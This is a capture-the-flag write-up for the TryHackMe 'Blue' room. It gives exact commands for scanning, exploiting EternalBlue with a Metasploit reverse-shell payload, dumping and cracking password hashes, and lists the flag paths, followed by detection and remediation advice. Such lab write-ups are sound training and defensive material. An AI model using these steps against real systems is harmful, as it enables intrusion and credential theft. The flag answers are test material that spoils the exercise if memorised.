# TryHackMe: Blue

| Field | Details |
|---|---|
| **Platform** | [TryHackMe](https://tryhackme.com/room/blue) |
| **Author** | obskurus ([tryhackme.com/p/obskurus](https://tryhackme.com/p/obskurus)) |
| **Difficulty** | Easy |
| **OS** | Windows 7 Professional (SP1) |
| **Topics** | SMB Enumeration, MS17-010 (EternalBlue), Hash Cracking, Windows Post-Exploitation |
| **Tools** | `nmap`, `msfconsole` (Metasploit), `john` (John the Ripper) |

---

## Table of Contents
1. [Reconnaissance & Vulnerability Scanning](#1-reconnaissance--vulnerability-scanning)
2. [Exploitation: MS17-010 (EternalBlue)](#2-exploitation-ms17-010-eternalblue)
3. [Privilege Escalation & Process Migration](#3-privilege-escalation--process-migration)
4. [Credential Dumping & Cracking](#4-credential-dumping--cracking)
5. [Flag Locations](#5-flag-locations)
6. [Blue Team Detection & Remediation](#6-blue-team-detection--remediation)

---

## 1. Reconnaissance & Vulnerability Scanning

Begin by scanning ports under `1000` with service version detection and Nmap's vulnerability scripts:

```bash
nmap -sV -Pn --script vuln -p 1-1000 -oN blue.nmap <TARGET_IP>
```

### Key Findings

| Port | State | Service | Notes |
|---|---|---|---|
| `135/tcp` | Open | `msrpc` | Microsoft Windows RPC |
| `139/tcp` | Open | `netbios-ssn` | Microsoft Windows netbios-ssn |
| `445/tcp` | Open | `microsoft-ds` | Windows 7 Professional 7601 SP1 |

The NSE script output (`smb-vuln-ms17-010`) confirms the host is **VULNERABLE** to **MS17-010 (CVE-2017-0143 / CVE-2017-0144)**—a critical remote code execution vulnerability in Microsoft's SMBv1 implementation, widely known as **EternalBlue**.

---

## 2. Exploitation: MS17-010 (EternalBlue)

Launch Metasploit and search for the EternalBlue module:

```bash
msfconsole -q
```

```text
msf6 > search ms17_010
msf6 > use exploit/windows/smb/ms17_010_eternalblue
```

Inspect and set the required options (`RHOSTS`, `LHOST`, and an `x64` Meterpreter payload):

```text
msf6 exploit(windows/smb/ms17_010_eternalblue) > set RHOSTS <TARGET_IP>
msf6 exploit(windows/smb/ms17_010_eternalblue) > set LHOST <YOUR_TUN0_IP>
msf6 exploit(windows/smb/ms17_010_eternalblue) > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6 exploit(windows/smb/ms17_010_eternalblue) > run
```

When the exploit succeeds, a `meterpreter` session opens directly with `NT AUTHORITY\SYSTEM` privileges (or can be backgrounded with `Ctrl+Z` and upgraded via `post/multi/manage/shell_to_meterpreter` if a raw shell is spawned).

---

## 3. Privilege Escalation & Process Migration

Verify the current context and running processes inside Meterpreter:

```text
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM

meterpreter > ps
```

Because kernel exploits can leave the initial injected thread unstable, migrate into a stable `x64` system process running as `NT AUTHORITY\SYSTEM` (such as `spoolsv.exe`):

```text
meterpreter > migrate <SPOOLSV_PID>
```

---

## 4. Credential Dumping & Cracking

With `SYSTEM` privileges, dump local SAM password hashes using `hashdump`:

```text
meterpreter > hashdump
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Jon:1000:aad3b435b51404eeaad3b435b51404ee:<NT_HASH>:::
```

Save Jon's NTLM hash to a file (`jon.hash`) and crack it offline with **John the Ripper** against `rockyou.txt`:

```bash
john --format=NT --wordlist=/usr/share/wordlists/rockyou.txt jon.hash
```

This recovers Jon's weak local password, demonstrating why post-exploitation credential hygiene matters even when an account isn't directly exposed over RDP/WinRM.

---

## 5. Flag Locations

Use Meterpreter's `search` command (`search -f flag*.txt`) or a Windows shell (`dir *flag*.txt /s /b`) to locate all three flags:

| Flag | Path | Concept Demonstrated |
|---|---|---|
| **Flag 1** | `C:\flag1.txt` | Initial foothold on the system root |
| **Flag 2** | `C:\Windows\System32\config\flag2.txt` | Elevated access to the protected SAM/SYSTEM config directory |
| **Flag 3** | `C:\Users\Jon\Documents\flag3.txt` | Access to privileged user data |

---

## 6. Blue Team Detection & Remediation

* **Patch Management:** Apply Microsoft Security Bulletin **MS17-010** immediately and migrate off end-of-life operating systems (Windows 7 reached end-of-support in January 2020).
* **Disable SMBv1:** Disable the legacy SMBv1 protocol across all endpoints and servers via Group Policy or PowerShell:
  ```powershell
  Disable-WindowsOptionalFeature -Online -FeatureName SMB1Protocol
  ```
* **Network Segmentation:** Block TCP ports `139` and `445` at perimeter firewalls and restrict lateral SMB traffic between workstations using host firewalls and VLAN segmentation.
* **SOC Monitoring & Triage:**
  - Alert on **SMBv1 negotiation traffic** (`Event ID` / Zeek `smb1` logs) from unexpected internal hosts.
  - Monitor EDR/Sysmon for anomalous process trees under `NT AUTHORITY\SYSTEM` (e.g., `spoolsv.exe` spawning `cmd.exe` or `powershell.exe`) and unexpected SAM registry/memory reads.
